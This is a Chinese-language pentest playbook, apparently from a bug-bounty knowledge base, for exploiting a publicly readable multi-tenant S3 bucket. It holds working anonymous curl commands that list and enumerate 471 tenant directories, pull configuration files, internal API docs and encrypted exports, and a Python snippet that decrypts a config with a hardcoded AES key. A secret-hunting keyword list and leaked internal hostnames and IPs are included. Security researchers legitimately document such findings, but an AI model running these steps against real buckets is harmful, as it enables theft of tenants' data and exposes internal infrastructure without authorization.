# 共享 S3 桶匿名 ListBucket + AllUsers ACL（多租户目录枚举）

## 目标形态
- 桶：`<bucket>`（ap-east-1），多租户 dev/静态资源共享桶
- 前置：`test-public-1.<cdn-domain>` / `test-public-2.<cdn-domain>`（CloudFront 自定义域，边缘 18.65.14.x / 18.244.179.x），可直连 `https://<bucket>.s3.ap-east-1.amazonaws.com/`
- 根因：Bucket ACL 显式 `Grant AllUsers READ` + `Grant AllUsers READ_ACP`

## 复现（零凭据，curl 必须 --noproxy '*'）

```bash
B=https://test-public-1.<cdn-domain>   # 或 https://<bucket>.s3.ap-east-1.amazonaws.com

# 1) 定性：匿名 ListBucket
curl -s --noproxy '*' -o list.xml -w '%{http_code} %{size_download}\n' \
  "$B/?list-type=2&max-keys=5"
# 200 + <ListBucketResult><Name><bucket>...  ⇒ 成立

# 2) 枚举顶层前缀/租户目录（单请求）
curl -s --noproxy '*' "$B/?list-type=2&delimiter=%2F" -o dirs.xml
grep -o '<Prefix>[^<]*' dirs.xml | sed 's/<Prefix>//' | sort -u > top_prefixes.txt
wc -l top_prefixes.txt          # 实测 531 个顶层前缀，其中 471 个 companyNNNNNN/ 租户目录

# 3) 根因：桶 ACL
curl -s --noproxy '*' "$B/?acl" -o acl.xml
grep -o 'AllUsers' acl.xml | wc -l   # ≥1 即 AllUsers 授权存在

# 4) 全量对象计数（分页跟随 NextContinuationToken；60 页 × 1000 仍 truncated ⇒ ≥60,000 对象）
curl -s --noproxy '*' "$B/?list-type=2&max-keys=1000" -o page1.xml
grep -c '<Contents>' page1.xml

# 5) 按前缀取高价值对象
curl -s --noproxy '*' "$B/<prefix>/cocos/config_data.json" -o cfg.b64   # 200 / 704B base64
curl -s --noproxy '*' "$B/<prefix>/authCode/domain_list.json"           # {"worker_domains":[...]}
curl -s --noproxy '*' "$B/<prefix>/apidoc/tasko.html" -o apidoc.html    # 内部 API 文档 67KB
curl -s --noproxy '*' "$B/<prefix>/siteadmin/" -o siteadmin.bin         # 加密 zip（业务明细导出）

# 6) 解密 config_data.json（AES-128-ECB, key = thanks,pig4cloud）
python3 - <<'PY'
import base64
from Crypto.Cipher import AES
raw = open('cfg.b64','rb').read().strip()
d = AES.new(b'thanks,pig4cloud', AES.MODE_ECB).decrypt(base64.b64decode(raw))
print(d.rstrip(b'\x00').decode('utf-8','replace'))
PY
# 实测明文结构（已脱敏）：
# {"web_domain":["https://web-<siteCode>.<brand>"],"pay_domain":[...],
#  "hotfix_domain":["https://update-<siteCode>.<brand>"],
#  "download_domain":[...],"issuedTime":"..."}

# 7) 影响边界：匿名写
printf 'probe' > p.txt
curl -s --noproxy '*' -X PUT --data-binary @p.txt -o put.out -w '%{http_code}\n' \
  "$B/probe-<rand>.txt"       # 403 AccessDenied ⇒ 只读不可写
```

## 判据
| 现象 | 结论 |
|---|---|
| GET `/?list-type=2` → 200 `<ListBucketResult>` | 匿名 ListBucket 成立 |
| `?acl` 含 `global/AllUsers` + `READ`/`READ_ACP` | 根因确认，全对象匿名可读 |
| `delimiter=%2F` 返回数百个同构前缀 | 共享多租户桶，横向面 = 前缀数 |
| PUT → 403 AccessDenied | 只读边界，不要报"可写/可植入" |

## 失败与常见误判
- 200 但正文是 HTML/代理页 → 没加 `--noproxy '*'`（或出口被 WAF 改写），这是本类第一误报源。
- 一个前置不通换另一个前置；两前置是同一桶的不同分配。
- ListBucket 403 → 桶可能真私有；改走对象级匿名读判定矩阵（kb id 504），勿直接判死。
- CloudFront 会缓存 403/404：加 `&r=<rand>` 或换前置重试。

## 高价值对象清单（按前缀扫时的关键词）
`config|setting|.json|.env|.yml|secret|key|token|domain|internal|apidoc|swagger|export|report|backup|.zip|.csv|.xlsx|.sql`

## 已在同一桶验证到的泄露面
- `/cocos/config_data.json` → siteCode 的 web/pay/hotfix/download/OSS 全套域名
- `/authCode/domain_list.json` → 内部 worker 域名
- `/apidoc/tasko.html` → 内部 API 文档
- 平台架构图、GoTranslate 翻译导出、`bank/<uid>` 图像、加密的「业务明细」CSV 导出 zip
- 对象元数据 → 内部 IP（10.244.x.x）、内部服务名（caller=*-biz-*-manager）、operator_id

## 影响定级建议
high：全桶匿名可枚举（数十万对象 / 数百租户目录）+ 配置与内部文档可直读；但匿名 PUT 403，未取得写权，故不按 critical 报。